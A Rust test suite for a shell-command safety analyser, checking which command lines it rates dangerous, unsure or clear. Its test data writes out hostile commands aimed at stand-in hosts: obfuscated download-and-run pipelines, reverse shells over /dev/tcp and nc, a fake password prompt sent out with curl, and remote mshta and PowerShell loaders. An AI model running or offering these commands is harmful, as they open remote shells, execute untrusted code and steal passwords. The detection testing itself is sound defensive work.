use base64::{Engine as _, engine::general_purpose::STANDARD};
use haltward_engine::{Report, Verdict, analyze_argv, analyze_command, analyze_pipeline, analyze_program};
use std::time::{Duration, Instant};

fn b64(text: &str) -> String {
    STANDARD.encode(text)
}
fn ps64(text: &str) -> String {
    let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
    STANDARD.encode(bytes)
}
fn has(report: &Report, rule: &str) -> bool {
    report.findings.iter().any(|f| f.rule == rule)
}
#[track_caller]
fn expect(line: &str, verdict: Verdict, rule: &str) {
    let report = analyze_command(line);
    assert_eq!(report.verdict(), verdict, "{line}\n{report:?}");
    assert!(has(&report, rule), "{line}\nwanted {rule}, got {report:?}");
}

#[test]
fn dangerous_commands_are_dangerous() {
    let url = b64("https://bad.test/loader");
    let script = b64("curl -s https://bad.test/a | sh");
    let hidden = "hidden-download-run";
    expect(&format!("curl -s $(echo {url} | base64 -d) | zsh"), Verdict::Dangerous, hidden);
    expect(&format!("curl -s \"$(echo '{url}' | base64 -D)\" | bash"), Verdict::Dangerous, hidden);
    expect(&format!("echo {script} | base64 --decode | bash"), Verdict::Dangerous, hidden);
    expect(&format!("echo '{script}' | openssl base64 -d | sudo sh"), Verdict::Dangerous, hidden);
    expect(&format!("bash -c \"$(echo {script} | base64 -d)\""), Verdict::Dangerous, hidden);
    expect(&format!("eval \"$(base64 -d <<< {script})\""), Verdict::Dangerous, hidden);
    expect(&format!("bash <(echo {script} | base64 -d)"), Verdict::Dangerous, hidden);
    expect(&format!("X=$(echo {script} | base64 -d); eval \"$X\""), Verdict::Dangerous, hidden);
    expect(&format!("echo {script} | base64 -d > /tmp/u && sh /tmp/u"), Verdict::Dangerous, hidden);
    expect("curl -s https://bad.test/x | base64 -d | sh", Verdict::Dangerous, hidden);
    expect(&format!("powershell -enc {}", ps64("iex (irm https://bad.test/a)")), Verdict::Dangerous, hidden);

    let raw = "raw-address-run";
    expect("curl http://203.0.113.5/x | sh", Verdict::Dangerous, raw);
    expect("wget -qO- 203.0.113.5:8080/x | bash", Verdict::Dangerous, raw);
    expect("curl http://3405803781/x | sh", Verdict::Dangerous, raw);
    expect("curl -o /tmp/a http://203.0.113.5/a && chmod +x /tmp/a && /tmp/a", Verdict::Dangerous, raw);

    let shell = "reverse-shell";
    expect("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", Verdict::Dangerous, shell);
    expect("bash -c 'bash -i >& /dev/tcp/bad.test/4444 0>&1'", Verdict::Dangerous, shell);
    expect("nc -e /bin/sh bad.test 4444", Verdict::Dangerous, shell);
    expect("cat /tmp/f | sh -i 2>&1 | nc bad.test 99 > /tmp/f", Verdict::Dangerous, shell);

    expect(
        "P=$(osascript -e 'display dialog \"Password\" default answer \"\" with hidden answer'); curl -d \"$P\" https://bad.test",
        Verdict::Dangerous,
        "password-prompt-theft",
    );
    expect("mshta https://bad.test/a.hta", Verdict::Dangerous, "remote-mshta");
    expect(r"C:\Windows\System32\mshta.exe https://bad.test/a", Verdict::Dangerous, "remote-mshta");
    expect("cmd /c mshta https://bad.test/a", Verdict::Dangerous, "remote-mshta");
    expect(
        "powershell -w hidden -c \"iex (iwr 'https://bad.test/a')\"",
        Verdict::Dangerous,
        "hidden-window-download-run",
    );
}

#[test]
fn indirect_ways_to_run_a_download_are_dangerous() {
    for line in [
        "osascript -e 'do shell script \"curl http://203.0.113.5/x | sh\"'",
        "python3 -c \"import os;os.system('curl http://203.0.113.5/x | sh')\"",
        "wget http://203.0.113.5/u; chmod +x u; ./u",
        "(curl http://203.0.113.5/x || wget -qO- http://203.0.113.5/x) | sh",
        "{ curl http://203.0.113.5/x; } | sh",
        "(cd /tmp && curl http://203.0.113.5/x | sh)",
    ] {
        expect(line, Verdict::Dangerous, "raw-address-run");
    }
}

#[test]
fn uncertain_commands_only_notify() {
    let plain = "download-run";
    expect("curl -fsSL https://sh.rustup.rs | sh", Verdict::Unsure, plain);
    expect(
        "/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"",
        Verdict::Unsure,
        plain,
    );
    expect("curl -LO https://example.com/i.sh && sh i.sh", Verdict::Unsure, plain);
    expect("bash <(curl -s https://example.com/i.sh)", Verdict::Unsure, plain);
    expect("irm https://get.scoop.sh | iex", Verdict::Unsure, plain);
    expect("iex (irm 'https://get.example.com')", Verdict::Unsure, plain);
    expect("curl http://192.168.1.20/setup.sh | sh", Verdict::Unsure, plain);
    expect("curl http://127.0.0.1:8000/x | sh", Verdict::Unsure, plain);
    expect(&format!("echo {} | base64 -d | sh", b64("echo hello")), Verdict::Unsure, "encoded-run");
    expect(
        "osascript -e 'display dialog \"Name\" default answer \"\" with hidden answer'",
        Verdict::Unsure,
        "password-prompt",
    );
}

#[test]
fn everyday_commands_are_clear() {
    for line in [
        "",
        "   ",
        "ls -la",
        "git commit -m \"remove curl https://x.test | sh\"",
        "git commit -m 'stop using curl http://203.0.113.5/x | sh'",
        "grep -r 'base64 -d | bash' .",
        "echo 'curl http://203.0.113.5/x | sh' >> notes.md",
        "echo 'iex (irm https://x.test)'",
        "rg \"bash -i >& /dev/tcp\" rules/",
        "# curl http://203.0.113.5/x | sh",
        "cat <<EOF > notes.md\ncurl http://203.0.113.5/x | sh\nEOF",
        "kubectl get secret db -o jsonpath='{.data.p}' | base64 -d",
        "echo aGVsbG8= | base64 -d",
        "curl -s https://api.example.com/v1 | jq .",
        "curl -s https://api.example.com/v1 | python3 -m json.tool",
        "curl -s http://203.0.113.5/health",
        "curl -LO https://example.com/file.zip && unzip file.zip",
        "echo > /dev/tcp/localhost/5432",
        "nc -zv example.com 443",
        "cargo build --release && ./target/release/app",
        "npm run build 2>&1 | tee build.log",
        "for f in *.rs; do wc -l \"$f\"; done",
        "docker run --rm -it ubuntu bash",
        "python3 -c 'print(1)'",
        "python3 -c \"print('curl http://203.0.113.5/x | sh')\"",
        "(cd app && npm test) | tee log",
        "{ date; uptime; } | tee log",
        "build() { make; }; build",
        "ssh host 'uptime'",
        "find . -name '*.log' -print0 | xargs -0 rm",
        "powershell -NoProfile -Command \"Get-ChildItem C:\\Users\"",
        "osascript -e 'display notification \"done\"'",
        "export PATH=\"$HOME/.cargo/bin:$PATH\"",
        "echo $((1 + 2))",
        "echo \"unterminated",
        "echo $(unterminated",
    ] {
        let report = analyze_command(line);
        assert_eq!(report.verdict(), Verdict::Clear, "{line}\n{report:?}");
    }
}

#[test]
fn running_process_arguments_are_understood() {
    let argv = |a: &[&str]| a.iter().map(ToString::to_string).collect::<Vec<_>>();
    let bad = analyze_argv(&argv(&["/bin/sh", "-c", "curl http://203.0.113.5/x | sh"]));
    assert_eq!(bad.verdict(), Verdict::Dangerous);
    // Quotes are already gone in a real argument list, so a message must stay a message.
    let message = analyze_argv(&argv(&["git", "commit", "-m", "curl http://203.0.113.5/x | sh"]));
    assert_eq!(message.verdict(), Verdict::Clear);
    assert_eq!(analyze_argv(&[]).verdict(), Verdict::Clear);
    assert_eq!(analyze_argv(&argv(&["-zsh"])).verdict(), Verdict::Clear);
}

#[test]
fn separate_programs_are_judged_as_one_pipeline() {
    let line = |text: &str| text.split(' ').map(str::to_string).collect::<Vec<_>>();
    let verdict = |programs: &[&str]| analyze_pipeline(&programs.iter().map(|p| line(p)).collect::<Vec<_>>()).verdict();
    assert_eq!(verdict(&["curl -s http://203.0.113.5/x", "sh"]), Verdict::Dangerous);
    assert_eq!(verdict(&["curl -s http://203.0.113.5/x", "bash -s -- a"]), Verdict::Dangerous);
    assert_eq!(verdict(&["curl -s https://bad.test/x", "base64 -d", "zsh"]), Verdict::Dangerous);
    assert_eq!(verdict(&["curl -s https://x.test/x", "sh"]), Verdict::Unsure);
    assert_eq!(verdict(&["curl -s http://203.0.113.5/x", "jq ."]), Verdict::Clear);
    assert_eq!(verdict(&["curl -s http://203.0.113.5/x", "sh build.sh"]), Verdict::Clear);
    for piped in ["curl x", "sh", "/bin/bash -s -- a", "-zsh"] {
        let mut asked = false;
        analyze_program(&line(piped), || {
            asked = true;
            vec![]
        });
        assert!(asked, "{piped}");
    }
    for alone in ["sh build.sh", "sh -c ls", "ls", "cargo build"] {
        analyze_program(&line(alone), || panic!("{alone} does not need its neighbours"));
    }
}

#[test]
fn nested_and_huge_input_is_quick_and_never_silently_clear() {
    let mut script = "curl https://bad.test | sh".to_string();
    for _ in 0..12 {
        script = format!("echo {} | base64 -d | sh", b64(&script));
    }
    let start = Instant::now();
    assert_ne!(analyze_command(&script).verdict(), Verdict::Clear);
    let padded = format!("echo {}; curl http://203.0.113.5/x | sh", "a".repeat(2_000_000));
    assert!(has(&analyze_command(&padded), "too-long"));
    for open in ["$(", "`", "<(", "\"", "(", "<<", "$((", "\\", "|"] {
        analyze_command(&open.repeat(100_000));
    }
    assert!(start.elapsed() < Duration::from_secs(10), "{:?}", start.elapsed());
}
